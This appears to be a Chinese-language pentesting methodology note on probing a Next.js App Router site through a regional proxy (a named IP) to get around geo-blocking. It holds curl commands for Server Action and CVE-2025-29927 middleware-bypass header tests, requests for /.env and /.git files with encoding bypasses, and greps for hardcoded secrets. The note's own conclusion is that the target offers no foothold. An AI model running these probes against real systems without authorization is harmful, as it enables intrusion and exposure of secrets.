前置：很多目标对非允许地域直连返回 307→/BLOCKIP/index.html，需经允许地域出口（本例 SG HTTP 代理 103.164.55.81:3128）。

一、先分清"代理/CDN 503"和"真 404"（最容易误判的一点）
- CDN/出口异常时整段返回 `503 190B`，body 是 `<html>...503 Service Temporarily Unavailable...nginx`，头里有 `server: PWS/8.3.1.0.8`、`x-px: ms ...(origin)`（阿里云 PX）、`x-ws-request-id` —— 这是**出口/CDN 侧故障，不是站点行为**。
- 判断：同一时刻打 `GET /` 也 503 → 全局故障；只有部分路径 503 → 才可能是目标行为。
- 做法：写一个 probe() 函数，每个路径重试 3~4 次（间隔 3s），把 503/000 当"未取到结果"而不是"结论"，只有拿到非 503 状态码才记账。本例该故障 23:33-23:36Z 持续约 3 分钟后自愈。

二、Next.js App Router 站点打击面清点清单（按性价比排序）
```bash
P="-x http://<region-egress-proxy>:3128"; B=https://<target>
probe(){ for i in 1 2 3 4; do r=$(curl -s -m 15 $P -o bb.txt -w '%{http_code}' "$@" 2>/dev/null); \
  if [ "$r" != "503" ] && [ "$r" != "000" ]; then echo "$r $(stat -c%s bb.txt)"; head -c 200 bb.txt; return; fi; sleep 3; done; echo ALL_503; }
```
1. 真实路由边界：`GET /api/<random>` 得到的 `404 + App Router 404 页(本例 7737B, 含 <!--buildId-->)` 是真不存在；`404 9B "Not Found"` 是 Next 静态层；`403 6135B "Access Blocked"` 是 CDN 敏感模式页（≠ 应用返回，别当成"文件存在但被拒"）。
2. Server Action：
   - 先 `grep -o '\$ACTION_\|createServerReference' chunks/*.js`，命中才是可 RCE 面；本例 0 命中。
   - `curl -X POST $B/ -H 'Next-Action: <0|随机hex|40位>' -H 'Content-Type: application/json' -d '[]'` → `404 "Server action not found."`(24B) 说明无 action 或无匹配 id。
   - 叠加 CVE-2025-29927：`-H 'x-middleware-subrequest: middleware'`、`-H 'x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware'`，仍 404 即中间件绕过面无。
3. source map：`/_next/static/chunks/app/<page>.js.map` → 404 9B 时无源码泄露。
4. RSC：`-H 'RSC: 1' -H 'Next-Router-State-Tree: %5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%5D%7D%2Cnull%2Cnull%2Ctrue%5D'`，回包只含页面自身内容＝无未渲染字段。
5. pages-data 路由：`/_next/data/<buildId>/index.json` → 404（App Router 无此路由，buildId 在 HTML 内 `\"b\":\"<buildId>\"`）。
6. 配置类：`/.env /.env.local /.env.production /.git/HEAD /.git/config /package.json /next.config.js`，CDN 敏感模式通常直接 403；编码绕过 `.env%2e` 会落 404。
7. chunk 审计：`grep -ohE '"/api/[a-zA-Z0-9_/.-]*"|https?://[a-zA-Z0-9._/-]+' *.js | sort -u` —— 分清"服务端 API"与"浏览器侧跨域 fetch"（本例 `https://m.<domain>/_analytics/_collect/webcheck` 是浏览器发的探活，不是服务端 SSRF 面）。查 `__ENV`、`NEXT_PUBLIC_*`、`DATADOG|SENTRY|SECRET|TOKEN` 有无硬编码。

三、匿名写接口（埋点/上报类）的可利用性判据
- 能写不等于有影响：判三件事 —— 有读端吗（有无 `/list /export /stats /dump` 或页面展示）、服务端会 fetch 提交内容吗（SSRF）、有没有第二条腿（上传/模板/server action/文件写）。
- 字段类型基本不校验（对象/数字/字符串都 200 ok）但零回显 → 只能算"宽松"，不可升级；异常输入 `500 0B` 无堆栈。
- 若存在读端页面 → 存储型 XSS 面成立，此时才值得再打。

四、坑
- 别把 CDN 503 当站点下线或当"目标拒绝"，会得出完全错误的阴性结论。
- 别在低危写接口上做万级批量（存储/CPU 消耗型 DoS），超出授权边界且无情报价值。
- 本例最终结论：全站 4 个真实路由（/、/_not-found、/api/health、/api/hit/record），三路（数据/配置/权限）全无着陆点。